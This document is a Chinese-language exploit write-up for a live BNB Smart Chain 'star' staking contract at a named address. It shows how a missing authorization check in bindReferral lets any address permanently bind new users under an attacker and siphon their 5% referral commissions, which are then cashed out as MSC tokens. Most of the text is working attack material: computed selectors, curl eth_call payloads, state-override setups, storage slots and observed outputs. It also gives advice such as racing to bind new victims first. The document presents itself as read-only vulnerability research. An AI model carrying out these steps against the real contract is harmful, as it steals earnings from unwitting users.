# BSC star：bindReferral 零授权 → 直推 5% 佣金铸造 → 兑成真实 MSC

目标：BSC 主网 star 合约 `0xe5832746125FF2775e8f2443044909eA349389CD`（Transparent Proxy）
实现：`0x0360f3bd19836e6ea06be006007546034d242801`（MorningStar.sol 系）
验证方式：只读 `eth_call` / `eth_getStorageAt` + state override，**未广播任何交易**（"潜在→可复现"，非链上实锤）。

> 与已有条目 `bsc-star-contract-bindreferral-missing-authz-permanent-refer` 的关系：那条只证到"无授权绑定关系可写入"。本条是同 primitive 的**资金链延伸**：绑定关系被 `staked→addStar` 当直推父地址读，按 5% mint 佣金，且可 unstake 兑成 MSC。

## 0. 关键 selector（别硬编码，用 keccak 现算）

| 函数 | selector |
|---|---|
| `bindReferral(address,address)` | `0x7a9a433c` |
| `isBindReferral(address)` | 现算 |
| `staked(address,uint256)`（证据中的 `0x8f169816`） | 现算 |
| `unstake(address)`（证据中的 `0xf2888dbb`） | 现算 |
| `balances(address)` / `totalSupply()`（`0x18160ddd`） | 现算 |

```python
from eth_utils import keccak
sel = lambda s: "0x" + keccak(text=s)[:4].hex()
enc_addr = lambda a: a.lower().replace("0x","").rjust(64,"0")
enc_uint = lambda n: hex(n)[2:].rjust(64,"0")

BIND   = sel("bindReferral(address,address)")
ISBIND = sel("isBindReferral(address)")
STAKED = sel("staked(address,uint256)")
```

## 1. 证明：任意未绑定地址可替任意第三方入树（无 msg.sender 校验）

基线：`isBindReferral(F)==0x0`（调用者完全未绑定）、`isBindReferral(A)==0x1`（A 已绑定）。

```bash
curl -sS --noproxy '*' -X POST https://bsc-rpc.publicnode.com \
  -H 'Content-Type: application/json' -d '{
  "jsonrpc":"2.0","id":1,"method":"eth_call","params":[
    {"from":"<未绑定EOA F>",
     "to":"0xe5832746125FF2775e8f2443044909eA349389CD",
     "data":"0x7a9a433c<abi(A)><abi(V)>"},
    "latest"]}'
```

判据：`{"result":"0x"}` 且无 `error` 字段 → 成功把第三方 V 绑到 A 之下。

对照（证明授权缺口 & 边界）：
- `_referral` 未绑定 → revert `referral must  binded`（注意中间是两个空格，照抄）
- `_user` 已绑定 → revert `user is binded`
- `from` 换成已绑定/未绑定地址结果不变 → 无 `msg.sender` 校验
- 实现 `dispatch` 无 unbind selector → 绑定**永久不可逆**
- owner 路径全死（附带情报）：`initialize` → `Initializable: contract is already initialized`；`syncBalance` / `transferOwnership` → `Ownable: caller is not the owner`（owner=`0x0`）→ 别指望官方侧回滚

## 2. 证明：绑定被 staked→addStar 读取，并按 5% 向直推父地址 mint

本轮 publicnode 不支持 `debug_traceCall`（返回 method not found），改用 **geth eth_call 的 state override** 做单次多读：把 star 的存储槽用 `stateDiff` 覆盖成目标现场，再把 MSC 代币地址的 code 覆盖成恒返回 1 的 stub（避免依赖真实 MSC 余额/价格）。

### state override 结构

```jsonc
[
  { "from": "<攻击者 F>", "to": "<探针合约 F>",
    "data": "<探针 runtime：CALL star.staked(V, amount) → STATICCALL balances(F)/ttiv(F)/totalSupply → RETURN 多字>",
    "gas": "0x1c9c380" },
  "latest",
  {
    "0xe5832746125FF2775e8f2443044909eA349389CD": {
      "stateDiff": {
        "<belongTo[V] 槽>":      "0x000...<A>",      // 把 V 的直推父改成攻击者 F
        "<lastStakeTimes[V]>":   "0x000...000",      // 清掉重复质押限制
        "<isStop[V]>":           "0x000...000",      // 用户未停用
        "<balances[F]>":         "0x000...<1e30 或 阈值对照值>"
      }
    },
    "<MSC 代币地址>": { "code": "0x600160005260206000f3" },  // 恒返回 1 的 stub
    "<探针地址 / 或给 EOA 注入 runtime>": { "code": "<探针 runtime>" }
  }
]
```

存储槽用 `keccak256(pad(addr) || pad(slotIndex))` 现算；slotIndex 从已验证实现源码（`0x0360f3bd…2801`）取，或对 0..30 逐个试读比对。本轮实测到的槽可作交叉校验：
- `belongTo[V]` = `0x620193facb905637e87b6655525eae9bc51ecbb143c44ba0c14a07f0abe16ba8` → `0x…<F>`
- `balances[F]` = `0xba083301cef8b3d855e22b888bbdc1616cd96b128eae267c76c6a54d391f6381`
- 另有 `0xcc4ec1bb…8042bcc`、`0xef3403e9…cf20ad` 被清零（`lastStakeTimes` / `isStop`）

### 判据

输入 `amount=59285432892597463512083`（18 位小数口径）：

| 读出量 | 预期 |
|---|---|
| `balances[F]` | `1e30 + tui`，本例 `0x0c9f2c9cddc9372bf022806fe1` ≈ 1e30 + **249.2297 star** |
| `ttiv[F]`（团队业绩） | 比零余额对照多 ≈ tui（本例 5233.83 vs 4984.62） |

其中 `tui` = 受害者本次质押所获 star 的 5%（不是质押金额的 5%；由合约按 MSC 价换算）。

## 3. 阈值边界：`if (tui <= balances[parent])`，无部分入账

同一请求只改 `balances[F]`：

- `249e18`（< tui≈249.23e18）→ `balances[F]` 仍 249.0，**零入账**
- `251e18`（> tui）→ `500.2289`（= 251 + 249.23），**全额入账**

→ 拿不到钱不等于漏洞不通：**必须先自持 ≥ tui 的 star**。这是资本门槛，不是漏洞失效。

## 4. 兑现：账面 star 经 unstake 变真实 MSC

探针：先 `STATICCALL MSC.balanceOf(F)`，再 `CALL star.unstake(F)`，再读 `balances(F)` / `unstakeTime(F)`；覆盖 `balances[F]=1e5 star`、`ttiv[F]=1e5`、`belongTo[F]=收益地址`、`unstakeTime[F]=0`。

```jsonc
{"from":"<F>","to":"<F>",
 "data":"0xf2888dbb<abi(F)>","gas":"0x1c9c380"}
```

实测回显：`call_success=1`；
- `MSC.balanceOf(F)`：`0 → 295.44239345751606`
- `balances(F)`：`1e5 → 99988.96`
- `unstakeTime(F) = 1794326866`

→ 劫持来的佣金是**可资金化**的，不是纯账面数字。

## 5. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| `method not found` / `-32601` | 该 RPC 不支持 `debug_traceCall` → 用 `eth_call` 第三参 state override，或换 drpc |
| revert `referral must  binded` | `_referral` 未绑定（注意报错里两个空格） |
| revert `user is binded` | 受害者已被别人先绑 → **窗口只对新用户开放**，抢绑要快 |
| 佣金一分没进 | `balances[F] < tui`，闸门硬拒；先 `staked` 备足 star |
| 佣金没进但余额没变、无 revert | 忘了 `lastStakeTimes[V]=0` / `isStop[V]=0`，或 `belongTo[V]` 覆盖槽算错（用 eth_getStorageAt 先核对当前值） |
| 本地代理下全部 revert / 空回显 | 代理按 Host 改写，一律 `--noproxy '*'` 或 `requests trust_env=False` |
| 误以为已上链 | `eth_call` 只是模拟；要"实锤"需真广播 `bindReferral` + 受害者真实质押，本条为只读复现 |

## 6. 影响与定级

- 抢绑任意新用户 → **永久**吃掉其全部质押的直推 5% 佣金（不可解绑、无 owner 兜底）
- 佣金可 unstake 兑成 MSC；攻击者自持资本可回收 → 净成本≈0
- 不直接转移受害者本金（`transferFrom` 仍要 allowance），故 medium
- 前置仅"受害者尚未入树"，无需任何权限
